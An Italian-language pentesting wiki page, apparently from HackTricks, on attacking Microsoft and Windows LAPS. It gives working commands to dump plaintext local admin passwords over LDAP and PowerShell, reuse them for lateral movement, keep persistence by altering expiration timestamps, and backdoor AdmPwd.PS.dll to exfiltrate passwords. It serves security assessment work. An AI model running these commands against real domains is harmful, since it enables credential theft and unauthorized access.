# LAPS

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basic-information"></span>Informazioni di base

Attualmente, durante una valutazione è possibile incontrare **2 varianti di LAPS** :

- **Microsoft LAPS legacy**: archivia la password dell'amministratore locale in **`ms-Mcs-AdmPwd`** e l'ora di scadenza in **`ms-Mcs-AdmPwdExpirationTime`**.
- **Windows LAPS** (integrato in Windows a partire dagli aggiornamenti di aprile 2023): può ancora emulare la modalità legacy, ma in modalità nativa usa gli attributi **`msLAPS-*`** , supporta la **crittografia delle password**, la **cronologia delle password**, e il **backup della password DSRM** per i controller di dominio.

LAPS è progettato per gestire le **password degli amministratori locali**, rendendole **univoche, casuali e modificate frequentemente** nei computer aggiunti al dominio. Se riesci a leggere questi attributi, di solito puoi **accedere all'host interessato come amministratore locale** . In molti ambienti, l'aspetto interessante non è solo leggere la password, ma anche scoprire **a chi è stato delegato l'accesso** agli attributi della password.

### <span class="translation-source-anchor" id="legacy-microsoft-laps-attributes"></span>Attributi di Microsoft LAPS legacy

Negli oggetti computer del dominio, l'implementazione di Microsoft LAPS legacy comporta l'aggiunta di due attributi:<sup>[[1]](#references)</sup>

- **`ms-Mcs-AdmPwd`**: **password dell'amministratore in testo semplice**
- **`ms-Mcs-AdmPwdExpirationTime`**: **ora di scadenza della password**

### <span class="translation-source-anchor" id="windows-laps-attributes"></span>Attributi di Windows LAPS

Windows LAPS nativo aggiunge diversi nuovi attributi agli oggetti computer:<sup>[[2]](#references)</sup>

- **`msLAPS-Password`**: blob della password in testo chiaro archiviato in formato JSON quando la crittografia non è abilitata
- **`msLAPS-PasswordExpirationTime`**: ora di scadenza pianificata
- **`msLAPS-EncryptedPassword`**: password corrente crittografata
- **`msLAPS-EncryptedPasswordHistory`**: cronologia delle password crittografata
- **`msLAPS-EncryptedDSRMPassword`** / **`msLAPS-EncryptedDSRMPasswordHistory`**: dati crittografati della password DSRM per i controller di dominio
- **`msLAPS-CurrentPasswordVersion`**: tracciamento delle versioni basato su GUID, usato dalla logica più recente di rilevamento dei rollback (schema della foresta di Windows Server 2025)

Quando **`msLAPS-Password`** è leggibile, il valore è un oggetto JSON contenente il nome dell'account, l'ora di aggiornamento e la password in testo chiaro, ad esempio:<sup>[[2]](#references)</sup>

```json
{"n":"Administrator","t":"1d8161b41c41cde","p":"A6a3#7%..."}
```

### <span class="translation-source-anchor" id="check-if-activated"></span>Verifica se è attivato

```bash
# Legacy Microsoft LAPS policy
reg query "HKLM\Software\Policies\Microsoft Services\AdmPwd" /v AdmPwdEnabled

dir "C:\Program Files\LAPS\CSE"
# Check if that folder exists and contains AdmPwd.dll

# Native Windows LAPS binaries / PowerShell module
Get-Command *Laps*
dir "$env:windir\System32\LAPS"

# Find GPOs that have "LAPS" or some other descriptive term in the name
Get-DomainGPO | ? { $_.DisplayName -like "*laps*" } | select DisplayName, Name, GPCFileSysPath | fl

# Legacy Microsoft LAPS-enabled computers (any Domain User can usually read the expiration attribute)
Get-DomainObject -SearchBase "LDAP://DC=sub,DC=domain,DC=local" |
  ? { $_."ms-mcs-admpwdexpirationtime" -ne $null } |
  select DnsHostname

# Native Windows LAPS-enabled computers
Get-DomainObject -LDAPFilter '(|(msLAPS-PasswordExpirationTime=*)(msLAPS-EncryptedPassword=*)(msLAPS-Password=*))' |
  select DnsHostname
```

## <span class="translation-source-anchor" id="laps-password-access"></span>Accesso alle password LAPS

Puoi **scaricare i criteri LAPS non elaborati** da `\\dc\SysVol\domain\Policies\{4A8A4E8E-929F-401A-95BD-A7D40E0976C8}\Machine\Registry.pol` e poi usare **`Parse-PolFile`** dal pacchetto [**GPRegistryPolicyParser**](https://github.com/PowerShell/GPRegistryPolicyParser) per convertire questo file in un formato leggibile.

### <span class="translation-source-anchor" id="legacy-microsoft-laps-powershell-cmdlets"></span>Cmdlet PowerShell di Microsoft LAPS legacy

Se è installato il modulo LAPS legacy, in genere sono disponibili i seguenti cmdlet:

```bash
Get-Command *AdmPwd*

CommandType     Name                                               Version    Source
-----------     ----                                               -------    ------
Cmdlet          Find-AdmPwdExtendedRights                          5.0.0.0    AdmPwd.PS
Cmdlet          Get-AdmPwdPassword                                 5.0.0.0    AdmPwd.PS
Cmdlet          Reset-AdmPwdPassword                               5.0.0.0    AdmPwd.PS
Cmdlet          Set-AdmPwdAuditing                                 5.0.0.0    AdmPwd.PS
Cmdlet          Set-AdmPwdComputerSelfPermission                   5.0.0.0    AdmPwd.PS
Cmdlet          Set-AdmPwdReadPasswordPermission                   5.0.0.0    AdmPwd.PS
Cmdlet          Set-AdmPwdResetPasswordPermission                  5.0.0.0    AdmPwd.PS
Cmdlet          Update-AdmPwdADSchema                              5.0.0.0    AdmPwd.PS

# List who can read the LAPS password of the given OU
Find-AdmPwdExtendedRights -Identity Workstations | fl

# Read the password
Get-AdmPwdPassword -ComputerName wkstn-2 | fl
```

### <span class="translation-source-anchor" id="windows-laps-powershell-cmdlets"></span>Cmdlet PowerShell di Windows LAPS

Windows LAPS nativo include un nuovo modulo PowerShell e nuovi cmdlet:

```bash
Get-Command *Laps*

# Discover who has extended rights over the OU
Find-LapsADExtendedRights -Identity Workstations

# Read a password from AD
Get-LapsADPassword -Identity wkstn-2 -AsPlainText

# Include password history if encryption/history is enabled
Get-LapsADPassword -Identity wkstn-2 -AsPlainText -IncludeHistory

# Query DSRM password from a DC object
Get-LapsADPassword -Identity dc01.contoso.local -AsPlainText

# Use alternate credentials for an authorized decryptor
$cred = Get-Credential CONTOSO\LAPSDecryptor
Get-LapsADPassword -Identity wkstn-2 -AsPlainText -DecryptionCredential $cred
```

Qui sono importanti alcuni dettagli operativi:<sup>[[3]](#references)</sup>

- **`Get-LapsADPassword`** gestisce automaticamente **LAPS legacy**, **Windows LAPS in testo non crittografato** e **Windows LAPS crittografato**.
- Se la password è crittografata e puoi **leggerla** ma non **decrittografarla** , il cmdlet restituisce metadati quali **`Source`**, **`DecryptionStatus`**, e **`AuthorizedDecryptor`** anche se non può restituire la password in testo non crittografato.
- In **Windows LAPS crittografato**, l'**autorizzazione di lettura** e l'**autorizzazione alla decrittografia** sono **controlli distinti**. L'accesso in lettura all'unità organizzativa o all'oggetto non implica automaticamente la possibilità di decrittografare **`msLAPS-EncryptedPassword`**.
- La **cronologia delle password** è disponibile solo quando è abilitata la **crittografia di Windows LAPS** .
- Nei controller di dominio, l'origine restituita può essere **`EncryptedDSRMPassword`**.

Questo è utile durante una valutazione, perché il campo **`AuthorizedDecryptor`** indica **per quale utente o gruppo è stato crittografato il blob**, trasformando spesso la lettura non riuscita di una password in un nuovo obiettivo per l'escalation dei privilegi.

### PowerView / LDAP

È possibile usare anche **PowerView** per scoprire **chi può leggere la password e leggerla**:

```bash
# Legacy Microsoft LAPS: find principals with rights over the OU
Find-AdmPwdExtendedRights -Identity Workstations | fl

# Legacy Microsoft LAPS: read the password directly from LDAP
Get-DomainObject -Identity wkstn-2 -Properties ms-Mcs-AdmPwd,ms-Mcs-AdmPwdExpirationTime

# Native Windows LAPS clear-text mode
Get-DomainObject -Identity wkstn-2 -Properties msLAPS-Password,msLAPS-PasswordExpirationTime
```

Se **`msLAPS-Password`** è leggibile, analizza il JSON restituito ed estrai **`p`** per la password e **`n`** per il nome dell'account amministratore locale gestito.

```bash
# Extract both the password and the real managed account name
$laps = (Get-DomainObject -Identity wkstn-2 -Properties msLAPS-Password)."msLAPS-Password" | ConvertFrom-Json
$laps.n
$laps.p
```

Il campo **`n`** è importante nelle distribuzioni più recenti, perché **la gestione automatica degli account di Windows LAPS** può impostare come obiettivo un **account personalizzato** anziché l'account **`Administrator`** predefinito, e i sistemi più recenti **Windows 11 24H2 / Windows Server 2025** possono persino **randomizzare** il nome di quell'account.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="linux--remote-tooling"></span>Linux / strumenti remoti

Gli strumenti moderni supportano sia Microsoft LAPS legacy sia Windows LAPS.

```bash
# NetExec / CrackMapExec lineage: dump LAPS values over LDAP
nxc ldap 10.10.10.10 -u user -p password -M laps

# Filter to a subset of computers
nxc ldap 10.10.10.10 -u user -p password -M laps -o COMPUTER='WKSTN-*'

# Use read LAPS access to authenticate to hosts at scale
nxc smb 10.10.10.0/24 -u user-can-read-laps -p 'Passw0rd!' --laps

# If the local admin name is not Administrator
nxc smb 10.10.10.0/24 -u user-can-read-laps -p 'Passw0rd!' --laps customadmin

# Legacy Microsoft LAPS with bloodyAD
bloodyAD --host 10.10.10.10 -d contoso.local -u user -p 'Passw0rd!' \
  get search --filter '(ms-mcs-admpwdexpirationtime=*)' \
  --attr ms-mcs-admpwd,ms-mcs-admpwdexpirationtime
```

Notes:

- Le versioni recenti di **NetExec** supportano **`ms-Mcs-AdmPwd`**, **`msLAPS-Password`** e **`msLAPS-EncryptedPassword`**.
- **`pyLAPS`** è ancora utile per usare **Microsoft LAPS legacy** da Linux, ma si limita a **`ms-Mcs-AdmPwd`**.
- Gli strumenti multipiattaforma più recenti, come **`LAPS4LINUX`**, quelli basati su **`dpapi-ng`** e i flussi di lavoro recenti con **NetExec** , possono gestire anche **Windows LAPS nativo** da host non Windows.
- Se nell'ambiente è in uso **Windows LAPS crittografato**, una semplice lettura LDAP non basta: è inoltre necessario essere un **decifratore autorizzato** (o disporre di materiale di decifratura equivalente, come il materiale offline della chiave radice DPAPI-NG del dominio).<sup>[[5]](#references)</sup>
- In **Windows 11 24H2 / Windows Server 2025**, non dare per scontato che l'amministratore locale gestito sia sempre **`Administrator`**. La gestione automatica degli account può creare un account personalizzato e, facoltativamente, assegnargli un nome casuale: prima di usare **`--laps`** su larga scala, individua il nome dell'account tramite **`n`** / **`Account`** .<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="directory-synchronization-abuse"></span>Abuso della sincronizzazione delle directory

Se disponi di autorizzazioni di **sincronizzazione delle directory** a livello di dominio, anziché dell'accesso diretto in lettura a ogni oggetto computer, LAPS può comunque essere interessante.

La combinazione di **`DS-Replication-Get-Changes`** con **`DS-Replication-Get-Changes-In-Filtered-Set`** o **`DS-Replication-Get-Changes-All`** può essere usata per sincronizzare attributi **riservati / filtrati per RODC** , come il legacy **`ms-Mcs-AdmPwd`**. BloodHound lo modella come **`SyncLAPSPassword`**. Consulta [DCSync](dcsync.md) per informazioni sui diritti di replica.

## LAPSToolkit

[LAPSToolkit](https://github.com/leoloobeek/LAPSToolkit) facilita l'enumerazione di LAPS tramite diverse funzioni.<sup>[[6]](#references)</sup>\
Una di queste consiste nell'analizzare **`ExtendedRights`** per **tutti i computer con LAPS abilitato.** In questo modo vengono individuati i **gruppi** a cui è stata **specificamente delegata la lettura delle password LAPS**, spesso utenti appartenenti a gruppi protetti.\
Un **account** che ha **aggiunto un computer** a un dominio ottiene `All Extended Rights` su quell'host; questo diritto consente all'**account** di **leggere le password**. L'enumerazione può mostrare un account utente in grado di leggere la password LAPS di un host. Questo può aiutarci a **prendere di mira utenti AD specifici** in grado di leggere le password LAPS.

```bash
# Get groups that can read passwords
Find-LAPSDelegatedGroups

OrgUnit                                           Delegated Groups
-------                                           ----------------
OU=Servers,DC=DOMAIN_NAME,DC=LOCAL                DOMAIN_NAME\Domain Admins
OU=Workstations,DC=DOMAIN_NAME,DC=LOCAL           DOMAIN_NAME\LAPS Admin

# Checks the rights on each computer with LAPS enabled for any groups
# with read access and users with "All Extended Rights"
Find-AdmPwdExtendedRights
ComputerName                Identity                    Reason
------------                --------                    ------
MSQL01.DOMAIN_NAME.LOCAL    DOMAIN_NAME\Domain Admins   Delegated
MSQL01.DOMAIN_NAME.LOCAL    DOMAIN_NAME\LAPS Admins     Delegated

# Get computers with LAPS enabled, expiration time and the password (if you have access)
Get-LAPSComputers
ComputerName                Password       Expiration
------------                --------       ----------
DC01.DOMAIN_NAME.LOCAL      j&gR+A(s976Rf% 12/10/2022 13:24:41
```

## <span class="translation-source-anchor" id="dumping-laps-passwords-with-netexec--crackmapexec"></span>Estrazione delle password LAPS con NetExec / CrackMapExec

Se non hai a disposizione una sessione PowerShell interattiva, puoi sfruttare questo privilegio da remoto tramite LDAP:

```bash
# Legacy syntax still widely seen in writeups
crackmapexec ldap 10.10.10.10 -u user -p password --kdcHost 10.10.10.10 -M laps

# Current project name / syntax
nxc ldap 10.10.10.10 -u user -p password -M laps
```

Questo estrae tutti i segreti LAPS che l'utente può leggere, consentendoti di spostarti lateralmente usando una password di amministratore locale diversa.

## <span class="translation-source-anchor" id="using-laps-password"></span>Uso della password LAPS

```bash
xfreerdp /v:192.168.1.1:3389 /u:Administrator
Password: 2Z@Ae)7!{9#Cq

python psexec.py Administrator@web.example.com
Password: 2Z@Ae)7!{9#Cq
```

## <span class="translation-source-anchor" id="laps-persistence"></span>Persistenza LAPS

### <span class="translation-source-anchor" id="expiration-date"></span>Data di scadenza

Una volta ottenuti i privilegi di amministratore, è possibile **ottenere le password** e **impedire** a un computer di **aggiornare** la propria **password** , **impostando la data di scadenza nel futuro**.

Microsoft LAPS legacy:

```bash
# Get expiration time
Get-DomainObject -Identity computer-21 -Properties ms-mcs-admpwdexpirationtime

# Change expiration time
## SYSTEM on the computer is needed
Set-DomainObject -Identity wkstn-2 -Set @{"ms-mcs-admpwdexpirationtime"="232609935231523081"}
```

Windows LAPS nativo usa invece **`msLAPS-PasswordExpirationTime`** :

```bash
# Read the current expiration timestamp
Get-DomainObject -Identity wkstn-2 -Properties msLAPS-PasswordExpirationTime

# Push the expiration into the future
Set-DomainObject -Identity wkstn-2 -Set @{"msLAPS-PasswordExpirationTime"="133801632000000000"}
```

> [!WARNING]
> La password continuerà comunque a ruotare se un **amministratore** usa **`Reset-AdmPwdPassword`** / **`Reset-LapsPassword`**, oppure se è abilitata l'opzione **Non consentire una durata della password superiore a quella richiesta dai criteri** .

### <span class="translation-source-anchor" id="snapshot-rollback-caveat-on-newer-windows-laps"></span>Avvertenza sul ripristino degli snapshot nelle versioni più recenti di Windows LAPS

I vecchi trucchi basati sul ripristino di snapshot / immagini sono **meno affidabili** contro le implementazioni recenti di **Windows LAPS** . In **Windows 11 24H2 / Windows Server 2025**, se lo schema della foresta include **`msLAPS-CurrentPasswordVersion`** (**schema della foresta di Windows Server 2025**), il client confronta un GUID memorizzato nella cache locale con il valore archiviato in AD e **ruota immediatamente la password** quando un ripristino crea uno **stato incoerente**.

In pratica, ciò significa che la persistenza basata su snapshot o i tentativi di ripristinare una vecchia password di amministratore locale nota possono essere rapidamente vanificati, invece di durare fino alla successiva scadenza normale.<sup>[[2]](#references)</sup>

Questa protezione si applica solo a **Windows LAPS basato su AD** e dipende comunque dalla possibilità per il computer ripristinato di **autenticarsi nuovamente in AD**. Se il computer non riesce più a comunicare con AD, la **cronologia delle password** o l'**accesso ai backup di AD** potrebbero ancora tornare utili.

### <span class="translation-source-anchor" id="automatic-account-management-tamper-caveat"></span>Avvertenza sulla manomissione della gestione automatica degli account

Quando è abilitata la **gestione automatica degli account** , Windows LAPS gestisce il ciclo di vita dell'account amministratore locale gestito. I tentativi imprevisti di rinominare, riconfigurare o manomettere in altro modo l'account possono essere rifiutati con **`STATUS_POLICY_CONTROLLED_ACCOUNT`** / **`ERROR_POLICY_CONTROLLED_ACCOUNT`**, perciò la persistenza che dipende dalla modifica silenziosa dell'account LAPS gestito è meno affidabile sugli endpoint più recenti.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="recovering-historical-passwords-from-ad-backups"></span>Recupero delle password storiche dai backup di AD

Quando sono abilitate la **crittografia di Windows LAPS e la cronologia delle password** , i backup di AD montati possono diventare un'ulteriore fonte di segreti. Se riesci ad accedere a uno snapshot di AD montato e a usare la **modalità di ripristino**, puoi recuperare le vecchie password archiviate senza comunicare con un controller di dominio attivo.<sup>[[3]](#references)</sup>

```bash
# Query a mounted AD snapshot on port 50000
Get-LapsADPassword -Identity wkstn-2 -AsPlainText -Port 50000 -RecoveryMode

# Historical entries if history is enabled
Get-LapsADPassword -Identity wkstn-2 -AsPlainText -IncludeHistory -Port 50000 -RecoveryMode
```

Questo è rilevante soprattutto in caso di **furto di backup di AD**, **abuso delle analisi forensi offline** o **accesso ai supporti per il ripristino di emergenza**.

### Backdoor

Il codice sorgente originale di Microsoft LAPS legacy è disponibile [qui](https://github.com/GreyCorbel/admpwd); è quindi possibile inserire una backdoor nel codice (ad esempio nel metodo `Get-AdmPwdPassword` in `Main/AdmPwd.PS/Main.cs`) che in qualche modo **esfiltri le nuove password o le memorizzi da qualche parte**.

Quindi, compila il nuovo `AdmPwd.PS.dll` e caricalo nel computer in `C:\Tools\admpwd\Main\AdmPwd.PS\bin\Debug\AdmPwd.PS.dll` (modificandone anche l'ora di modifica).

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [Introduzione a Microsoft LAPS – Soluzione per le password degli amministratori locali](https://4sysops.com/archives/introduction-to-microsoft-laps-local-administrator-password-solution/)
- [2] [Estensioni dello schema e dei diritti di Windows LAPS per Active Directory di Windows Server](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-technical-reference)
- [3] [Introduzione a Windows LAPS e Active Directory di Windows Server](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-scenarios-windows-server-active-directory)
- [4] [Modalità di gestione degli account di Windows LAPS](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-concepts-account-management-modes)
- [5] [Internals di LAPS 2.0 - Blog XPN Infosec](https://blog.xpnsec.com/lapsv2-internals/)
- [6] [LAPSToolkit - leoloobeek](https://github.com/leoloobeek/LAPSToolkit)

{{#include ../../banners/hacktricks-training.md}}
